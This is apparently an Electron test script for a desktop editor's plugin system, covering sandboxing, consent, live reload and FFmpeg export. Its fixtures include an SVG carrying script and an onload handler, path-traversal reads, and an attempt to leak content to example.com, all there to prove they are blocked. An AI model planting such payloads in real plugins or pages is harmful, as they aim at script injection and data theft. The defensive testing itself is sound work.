// npm run build && node_modules/.bin/electron scripts/test-plugins.cjs
// Real windows, sandboxed pages, processes and FFmpeg: file and folder plugins, pictures, isolation, live reload.
const { app } = require('electron')
const assert = require('node:assert/strict')
const { execFileSync } = require('node:child_process')
const { cpSync, mkdtempSync, realpathSync, mkdirSync, writeFileSync, readFileSync, existsSync, readdirSync, rmSync } = require('node:fs')
const { tmpdir } = require('node:os')
const { join } = require('node:path')
const { setTimeout: wait } = require('node:timers/promises')
const tmp = realpathSync(mkdtempSync(join(tmpdir(), 'bohu-plugins-')))
const profile = join(tmp, 'profile'), root = join(tmp, '项目 1')
mkdirSync(profile)
mkdirSync(join(root, '素材'), { recursive: true })
mkdirSync(join(root, '旅行.reel'))
app.setPath('userData', profile)
app.setPath('sessionData', profile)
app.dock?.hide()
process.env.PATH += ':/opt/homebrew/bin:/usr/local/bin'
for (const [name, color] of [['开场', 'red'], ['结尾', 'blue']])
  execFileSync('ffmpeg', ['-v', 'error', '-y', '-f', 'lavfi', '-i', `testsrc2=s=640x360:d=4`, '-f', 'lavfi', '-i', 'sine=d=4', '-vf', `drawbox=c=${color}:t=40`, '-pix_fmt', 'yuv420p', join(root, '素材', name + '.mp4')])
writeFileSync(join(root, '对白.srt'), '1\n00:00:01,000 --> 00:00:03,000\n你好\n\n2\n00:00:02,000 --> 00:00:04,000\n重叠的一句\n\n坏掉的一段\n')
writeFileSync(join(root, '看板.board'), 'todo: 写脚本')
mkdirSync(join(root, '页面'))
writeFileSync(join(root, '页面', '首页.css'), 'body{background:rgb(1,2,3)}')
writeFileSync(join(root, '首页.html'), '<!doctype html><link rel="stylesheet" href="页面/首页.css"><img src="素材/图.png"><script src="https://example.com/x.js"></script><h1>首页</h1><a href="页面/首页.css" target="_blank">样式</a><p id="a"></p><script>fetch("看板.board").then(r=>r.text()).then(t=>a.textContent=t,()=>a.textContent="读不到")</script>')
// A folder plugin with a program of its own. The application used to ship it.
cpSync(join(__dirname, '../tests/fixtures/reel'), join(root, '.bohu', 'plugins', 'reel'), { recursive: true })
const board = join(root, '.bohu', 'plugins', 'board')
mkdirSync(board, { recursive: true })
const manifest = { id: 'board', name: '看板', version: '0.1.0', api: 1, views: [{ id: 'main', title: '看板', entry: 'index.html', files: ['*.board'] }] }
const page = (script) => `<!doctype html><meta charset="utf-8"><h1>看板</h1><p id="out"></p><script src="bohu.js"></script><script>${script}</script>`
manifest.look = { icon: 'icon.svg', cover: 'cover.svg', color: '#b0457a' }
writeFileSync(join(board, 'icon.svg'), '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><rect x="3" y="4" width="18" height="16" rx="3"/><path d="M9 4v16M15 4v16"/></svg>')
// A picture that would like to be more than that.
writeFileSync(join(board, 'cover.svg'), '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 900 400" onload="window.pwned=1"><script>window.pwned=1;fetch("https://example.com/s")</script><image href="https://example.com/p.png" width="9" height="9"/>'
  + [0, 1, 2].map((c) => '<rect x="' + (150 + c * 210) + '" y="70" width="180" height="260" rx="18" fill="#b0457a" opacity=".16"/>' + Array.from({ length: 3 - c }, (_, r) => '<rect x="' + (168 + c * 210) + '" y="' + (92 + r * 78) + '" width="144" height="60" rx="10" fill="#b0457a" opacity=".6"/>').join('')).join('') + '</svg>')
writeFileSync(join(board, 'plugin.json'), JSON.stringify(manifest))
writeFileSync(join(board, 'index.html'), page(`(async()=>{
  const can = async f => { try { await f(); return 'yes' } catch (e) { return 'no' } }
  await bohu.ready
  document.getElementById('out').textContent = JSON.stringify({ text: (await bohu.files.read()).text, origin: self.origin, parent: await can(() => parent.document.body), desktop: typeof window.desktop,
    storage: await can(() => localStorage.length), net: await can(() => fetch('https://example.com')), other: await can(() => bohu.files.read('../对白.srt')) })
})()`))
writeFileSync(join(profile, 'config.json'), JSON.stringify({ root }))
require('./own-plugins.cjs').install(tmp, profile)

let step = ''
async function test(win) {
  const web = win.webContents, run = (code) => web.executeJavaScript(code)
  const until = async (work, note) => { step = note; for (let n = 0; n < 300; n++) { if (await Promise.race([work(), wait(3000)])) return; await wait(50) } throw Error('Timeout: ' + note + '\n' + await run("document.querySelector('.wb-content')?.innerText.slice(-800)")) }
  const shot = async (name) => { if (process.env.BOHU_TEST_SHOT) { await wait(600); writeFileSync(join(process.env.BOHU_TEST_SHOT, name + '.png'), (await web.capturePage()).toPNG()) } }
  // Pages of background tabs stay alive, so find one by its heading.
  const frame = async (title) => {
    for (const f of web.mainFrame.framesInSubtree) {
      if (f === web.mainFrame || !f.url.startsWith('cfb://plugin-') || f.url.includes('thumb.html')) continue
      if (await Promise.race([f.executeJavaScript(`(document.title||document.querySelector('h1')?.textContent)===${JSON.stringify(title)}`).catch(() => false), wait(500)]) === true) return f
    }
  }
  const within = (title) => async (code) => (await frame(title))?.executeJavaScript(code).catch(() => undefined)
  const inside = within('字幕'), at = within('剪辑')
  const view = async (name) => { await run("document.querySelector('.view-choice').click()"); const item = `[...document.querySelectorAll('.canvas-menu [role=menuitem]')].find(b=>b.textContent===${JSON.stringify(name)})`; await until(() => run('!!' + item), 'menu ' + name); await run(item + '.click()'); await wait(250) }
  const item = (name) => `document.querySelector('.directory button.directory-entry[title="${name}"]')`
  const open = async (name) => {
    if (!await run("!!document.querySelector('.directory')")) {
      const tab = `[...document.querySelectorAll('.wb-tab [role=tab]')].find(t=>t.getAttribute('aria-label')==='${name}')`
      if (await run('!!' + tab)) return run(tab + '.click()')
      await view('List')
    }
    await until(() => run('!!' + item(name)), 'listed ' + name)
    await run(item(name) + ".dispatchEvent(new MouseEvent('dblclick',{bubbles:true}))")
  }
  const text = (selector) => run(`document.querySelector(${JSON.stringify(selector)})?.innerText ?? ''`)
  await until(() => run("!!document.querySelector('.view-choice') && !!document.querySelector('#stage')"), 'workbench')
  await run("window.desktop.plugins.list().then(l=>l.find(p=>p.id==='reel')).then(p=>window.desktop.plugins.enable(p.key,true,p.permissions))")
  // Entries the canvas receives: a folder plugin is one item with a picture.
  const list = await run(`window.desktop.list(${JSON.stringify(root)})`)
  const cut = list.find((e) => e.name === '旅行.reel')
  assert.deepEqual([cut.kind, cut.fileType, cut.plugin.folder], ['file', 'plugin', true])
  assert.equal(list.find((e) => e.name === '看板.board').plugin, undefined)
  const thumbs = () => existsSync(join(profile, 'thumbs')) ? readdirSync(join(profile, 'thumbs')).filter((n) => n.startsWith('plugin-')) : []
  await until(() => thumbs().length >= 2, 'canvas pictures drawn by plugins')
  await until(() => run("!document.querySelector('.plugin-offscreen')"), 'drawing pages are removed')
  await shot('canvas')

  // Subtitles: edit, save and keep what is not understood.
  await open('对白.srt')
  await until(() => inside("document.querySelectorAll('.cue').length===3"), 'subtitles')
  assert.match(await inside("document.getElementById('list').innerText"), /时间重叠[\s\S]*坏掉的一段/)
  await shot('subtitles')
  await inside("(t=>{t.value='改过';t.dispatchEvent(new Event('input'))})(document.querySelector('textarea'))")
  await until(() => run("!!document.querySelector('.tab-dirty')"), 'unsaved mark')
  await inside("document.getElementById('save').click()")
  await until(() => readFileSync(join(root, '对白.srt'), 'utf8').includes('改过'), 'saved')
  assert.match(readFileSync(join(root, '对白.srt'), 'utf8'), /坏掉的一段/)
  await until(() => run("!document.querySelector('.tab-dirty')"), 'saved mark')

  // The ordinary viewer is one step away, and so is the way back.
  await run("[...document.querySelectorAll('.plugin-page:not([hidden]) header button')][0].click()")
  await until(() => text('.wb-preview .cm-content').then((t) => t.includes('坏掉的一段')), 'built-in text viewer')
  await run("document.querySelector('.plugin-return').click()")
  await until(() => run("!!document.querySelector('.plugin-page:not([hidden])')"), 'plugin again')

  const outside = []
  web.session.webRequest.onBeforeRequest({ urls: ['https://*/*', 'http://*/*'] }, (details, done) => { outside.push(details.url); done({ cancel: true }) })
  // A project plugin asks first, then runs without reaching anything but its file.
  await run("[...document.querySelectorAll('.wb-side button, .wb button')].find(b=>b.textContent.trim()==='插件'||b.textContent.trim()==='Plugins').click()")
  await until(() => run("!!document.querySelector('.plugin-center')"), 'manager')
  await until(() => run("document.querySelectorAll('.plugin-switch').length>=4"), 'list')
  await run("[...document.querySelectorAll('.plugin-card')].find(l=>l.innerText.includes('看板')).querySelector('.plugin-switch').click()")
  await until(() => run("!!document.querySelector('.plugin-consent')"), 'consent')
  await shot('manager')
  const bitmap = require('electron').nativeImage.createFromBuffer(Buffer.alloc(16 * 16 * 4, 200), { width: 16, height: 16 })
  for (const [name, data] of [['b.png', bitmap.toPNG()], ['b.jpg', bitmap.toJPEG(80)]]) {
    const dir = join(root, '.bohu', 'plugins', 'bitmap')
    mkdirSync(dir, { recursive: true }); writeFileSync(join(dir, name), data); writeFileSync(join(dir, 'index.html'), '')
    writeFileSync(join(dir, 'plugin.json'), JSON.stringify({ ...manifest, id: 'bitmap', name: '位图', look: { cover: name } }))
    await until(async () => (await run("window.desktop.plugins.list().then(l=>l.find(p=>p.id==='bitmap')?.problems.join())")) === '', name)
  }
  rmSync(join(root, '.bohu', 'plugins', 'bitmap'), { recursive: true })
  // Its own look is there before it may run, and is a picture and nothing else.
  await until(() => run("(i=>!!i&&i.complete&&i.naturalWidth>0)(document.querySelector('.plugin-detail .plugin-art img'))"), 'cover')
  assert.ok(await run("getComputedStyle(document.querySelector('.plugin-detail .plugin-mark i.plugin-glyph')).maskImage.startsWith('url(\"blob:')"))
  assert.equal(await run("getComputedStyle(document.querySelector('.plugin-detail')).getPropertyValue('--tint')"), '#b0457a')
  assert.deepEqual([await run('window.pwned ?? null'), outside], [null, []])
  await run("document.querySelector('.plugin-consent .primary').click()")
  await until(() => run("document.querySelector('.plugin-detail .plugin-switch')?.getAttribute('aria-checked')==='true'"), 'enabled')
  await run("document.querySelector('.plugin-center header button').click()")
  await until(() => run("document.querySelectorAll('.plugin-card').length>=5"), 'back in the list')
  await run("document.querySelector('.plugin-center header button').click()")
  await until(() => run("!document.querySelector('.plugin-center')"), 'closed')
  await open('看板.board')
  await until(() => run("!!document.querySelector('.wb-tab [aria-label=\"看板.board\"] i.plugin-glyph') && !!document.querySelector('.plugin-page:not([hidden])>header>i.plugin-glyph')"), 'its icon on the tab and the page')
  const card = within('看板')
  await until(() => card("document.getElementById('out').textContent.length>10"), 'board')
  const facts = JSON.parse(await card("document.getElementById('out').textContent"))
  assert.deepEqual(facts, { text: 'todo: 写脚本', origin: 'null', parent: 'no', desktop: 'undefined', storage: 'no', net: 'no', other: 'no' })

  // The reason is shown, also when it is a field of an object. A notice of the browser about sizes is not an error.
  await card("window.dispatchEvent(new ErrorEvent('error',{message:'ResizeObserver loop completed with undelivered notifications.'}));console.error('读取失败',{id:7,error:new TypeError('no such clip')})")
  await until(() => run("!!document.querySelector('.plugin-page:not([hidden]) .plugin-errors')"), 'reported')
  const said = () => run("document.querySelector('.plugin-page:not([hidden]) .plugin-errors pre')?.textContent ?? ''")
  await until(async () => (await said()).endsWith('读取失败 {"id":7,"error":"TypeError: no such clip"}'), 'the reason')
  assert.doesNotMatch(await said(), /ResizeObserver/)
  await run("document.querySelector('.plugin-page:not([hidden]) .plugin-errors button').click()")

  // Leaving for another address would be a way to carry the content out.
  const asked = []
  web.session.webRequest.onBeforeRequest({ urls: ['https://*/*', 'http://*/*'] }, (details, done) => { asked.push(details.url); done({ cancel: true }) })
  await card("location.href = 'https://example.com/?' + encodeURIComponent('content')")
  await wait(600)
  await card("open('https://example.com/?popup')")
  await wait(200)
  assert.deepEqual(asked, [])
  await run("document.querySelector('.plugin-page:not([hidden]) header .plugin-icon').click()")
  await until(async () => (await card("document.getElementById('out').textContent.length")) > 10, 'board again')

  // A web page shows as it looks. Its scripts read the project or use the network, not both.
  await open('首页.html')
  const site = () => web.mainFrame.framesInSubtree.find((f) => /\/(site|web)\//.test(f.url)), look = (code) => site()?.executeJavaScript(code).catch(() => undefined)
  await until(async () => await look("getComputedStyle(document.body).backgroundColor") === 'rgb(1, 2, 3)', 'page with its style')
  await until(async () => await look("document.getElementById('a').textContent") === 'todo: 写脚本', 'reads beside it')
  assert.deepEqual(asked, [], 'offline')
  assert.ok(await look('innerHeight') > 300, 'fills the tab')
  assert.deepEqual(await look(`(async()=>{const can=async f=>{try{await f();return true}catch{return false}};return[self.origin,await can(()=>parent.document.body),await can(()=>fetch('https://example.com')),await can(()=>fetch(location.href.replace(/site.*/,'file/'),{method:'POST',body:'x'}).then(r=>{if(!r.ok)throw 1}))]})()`), ['null', false, false, false])
  await shot('webpage')
  const pages = within('网页')
  await until(() => pages("!document.getElementById('note').hidden"), 'says what is missing')
  await pages("document.getElementById('allow').click()")
  await until(async () => /\/web\//.test(site()?.url ?? '') && await look("document.getElementById('a').textContent") === '读不到', 'online reads nothing of the project')
  await until(() => asked.some((u) => u === 'https://example.com/x.js'), 'asks the network')
  await pages("document.getElementById('net').click()")
  await until(async () => /\/site\//.test(site()?.url ?? ''), 'offline again')
  writeFileSync(join(root, '页面', '首页.css'), 'body{background:rgb(4,5,6)}')
  await until(async () => await look("getComputedStyle(document.body).backgroundColor") === 'rgb(4, 5, 6)', 'follows its style')

  // A link to a new window opens a tab, once someone clicks it.
  const tabs = () => run("[...document.querySelectorAll('.wb-tab [role=tab]')].map(t=>t.getAttribute('aria-label')).join()")
  await look("document.querySelector('a').click()")
  await wait(500)
  assert.doesNotMatch(await tabs(), /首页\.css/)
  await (await frame('网页')).executeJavaScript('0', true) // What a real click leaves behind.
  await look("document.querySelector('a').click()")
  await until(async () => /首页\.css/.test(await tabs()), 'the link in a tab')

  // An endless loop stops the page, not the application.
  await open('看板.board')
  const board1 = await frame('看板')
  assert.notEqual(board1.osProcessId, web.getOSProcessId(), 'pages run in a process of their own')
  assert.notEqual(board1.osProcessId, (await frame('字幕')).osProcessId, 'and not with each other')
  void board1.executeJavaScript('while(true){}').catch(() => {})
  await wait(300)
  assert.ok(await inside('1+1') === 2, 'other plugins go on')
  const before = Date.now()
  await run('1+1')
  assert.ok(Date.now() - before < 1000)
  await until(() => run("!!document.querySelector('.plugin-page:not([hidden]) .plugin-note[role=alert]')"), 'unresponsive notice')
  await shot('stuck')
  await run("document.querySelector('.plugin-page:not([hidden]) .plugin-note[role=alert] button').click()")
  await until(() => run("!document.querySelector('.plugin-page:not([hidden]) .plugin-note[role=alert]')"), 'reloaded')
  await until(async () => (await card("document.getElementById('out').textContent.length")) > 10, 'works again')

  // Cutting: add clips, split, keep the edit while another tab is open, export with its own process.
  await open('旅行.reel')
  await until(() => at("document.querySelectorAll('#media button').length===2 && [...document.querySelectorAll('#media small')].every(s=>s.textContent.includes(':'))"), 'media list with lengths')
  for (const i of [0, 1]) { await at(`document.querySelectorAll('#media button')[${i}].click()`); await until(() => at(`document.querySelectorAll('.clip').length===${i + 1}`), 'clip ' + i) }
  await at("project.clips[0].out=2; at=1; document.getElementById('split').click()")
  await until(() => at("document.querySelectorAll('.clip').length===3"), 'split')
  const file = join(root, '旅行.reel', 'timeline.json')
  await until(() => existsSync(file) && JSON.parse(readFileSync(file, 'utf8')).clips.length === 3, 'autosave')
  await at("document.getElementById('play').click()")
  await until(() => at('at>1.3 && !video.paused'), 'plays across clips')
  await at("document.getElementById('play').click()")
  await shot('cutting')
  await open('对白.srt')
  await until(() => run("document.querySelector('.plugin-page:not([hidden])').getAttribute('aria-label').includes('对白')"), 'other tab')
  await open('旅行.reel')
  assert.equal(await at("document.querySelectorAll('.clip').length"), 3)
  await at("document.getElementById('export').click()")
  await until(() => existsSync(join(root, '旅行.reel', '成片.mp4')), 'export')
  const length = Number(execFileSync('ffprobe', ['-v', 'error', '-show_entries', 'format=duration', '-of', 'csv=p=0', join(root, '旅行.reel', '成片.mp4')]).toString())
  assert.ok(Math.abs(length - 6) < 0.3, 'exported ' + length + ' s')
  await until(() => text('.pv-name').then((t) => t === '成片.mp4'), 'result opens')

  // Its picture follows the edit, and the ordinary folder stays one step away.
  const seen = thumbs().length
  await view('Canvas')
  await until(() => thumbs().length > seen, 'new picture')
  await wait(800)
  await shot('canvas-after')

  // A plugin being written reloads when its files change, and its errors are shown.
  const { dir } = await run("window.desktop.plugins.develop('便签','memo-1')")
  writeFileSync(join(root, 'a.memo-1'), 'hello memo')
  await open('a.memo-1')
  await until(() => text('.plugin-page:not([hidden]) header').then((t) => t.includes('便签')), 'new plugin')
  writeFileSync(join(dir, 'ui', 'index.html'), page('missing()'))
  await until(() => run("!!document.querySelector('.plugin-page:not([hidden]) .plugin-errors')"), 'error shown after live reload')
  console.log('PASS folder and file plugins, pictures, consent, sandbox, web pages, endless loop, editing, export process, live reload')
}
const fail = (error) => { console.error(error); app.exit(1) }
setTimeout(async () => { const w = require('electron').BrowserWindow.getAllWindows()[0]; if (process.env.BOHU_TEST_SHOT) writeFileSync(join(process.env.BOHU_TEST_SHOT, 'timeout.png'), (await w.webContents.capturePage()).toPNG()); fail(Error('Test timed out at: ' + step)) }, 60000)
app.on('quit', () => rmSync(tmp, { recursive: true, force: true }))
app.once('browser-window-created', (_event, win) => {
  win.hide()
  win.webContents.setBackgroundThrottling(false)
  win.webContents.once('did-finish-load', () => test(win).then(() => app.exit(0), fail))
})
// A packed build can be tested the same way.
require(process.env.BOHU_PAYLOAD || '../out/main/index.js')
